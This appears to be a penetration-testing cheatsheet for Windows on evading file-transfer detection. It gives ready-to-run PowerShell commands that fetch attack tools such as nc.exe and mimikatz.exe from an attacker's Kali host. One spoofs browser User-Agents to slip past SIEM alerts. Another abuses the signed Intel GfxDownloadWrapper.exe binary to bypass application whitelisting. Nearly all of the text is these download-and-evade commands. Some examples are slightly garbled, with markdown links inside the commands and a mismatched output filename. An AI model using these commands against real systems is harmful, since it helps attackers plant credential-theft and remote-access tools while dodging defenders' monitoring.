## Evading File Transfer Detection — Commands & Tools Cheatsheet (Windows Only)

### Quick Placeholder Guide

* `<BROWSER_NAME>`: Built-in browser profile in `PSUserAgent` (`Chrome`, `FireFox`, `InternetExplorer`, `Opera`, or `Safari`).
* `<KALI_IP>`: IP address of your Kali attack machine (e.g., `10.10.10.32`).
* `<REMOTE_FILE>`: Name of the file hosted on your Kali HTTP server (e.g., `nc.exe` or `mimikatz.exe`).
* `<DEST_PATH>`: Full destination path on the Windows target (e.g., `C:\Users\Public\nc.exe` or `C:\Temp\nc.exe`).

---

### 1. List Built-in PowerShell User-Agent Strings — Windows Only

* **Use Case:** Enumerate the exact browser User-Agent strings available natively inside PowerShell's `PSUserAgent` class before spoofing an HTTP request.

**Command:**

```powershell
[Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() | Select-Object Name,@{label="User Agent";Expression={[Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)}} | fl
```

---

### 2. Download File with Spoofed Browser User-Agent (`Invoke-WebRequest`) — Windows Only

* **Use Case:** Evade SIEM alerts and User-Agent blacklists by disguising PowerShell's `Invoke-WebRequest` traffic as a legitimate browser (such as Chrome or Firefox).

**Template:**

```powershell
$UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::<BROWSER_NAME>; Invoke-WebRequest http://<KALI_IP>/<REMOTE_FILE> -UserAgent$UserAgent -OutFile "<DEST_PATH>"
```

**Example:**

```powershell
$UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome; Invoke-WebRequest [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"
```

---

### 3. Download File via Intel Graphics Binary (`GfxDownloadWrapper.exe`) — Windows Only

* **Use Case:** Bypass application whitelisting rules that block PowerShell or `certutil.exe` by abusing the signed Intel Graphics Driver executable (`GfxDownloadWrapper.exe`) to download remote files.

**Template:**

```powershell
GfxDownloadWrapper.exe "http://<KALI_IP>/<REMOTE_FILE>" "<DEST_PATH>"
```

**Example:**

```powershell
GfxDownloadWrapper.exe "[http://10.10.10.132/mimikatz.exe](http://10.10.10.132/mimikatz.exe)" "C:\Temp\nc.exe"
```
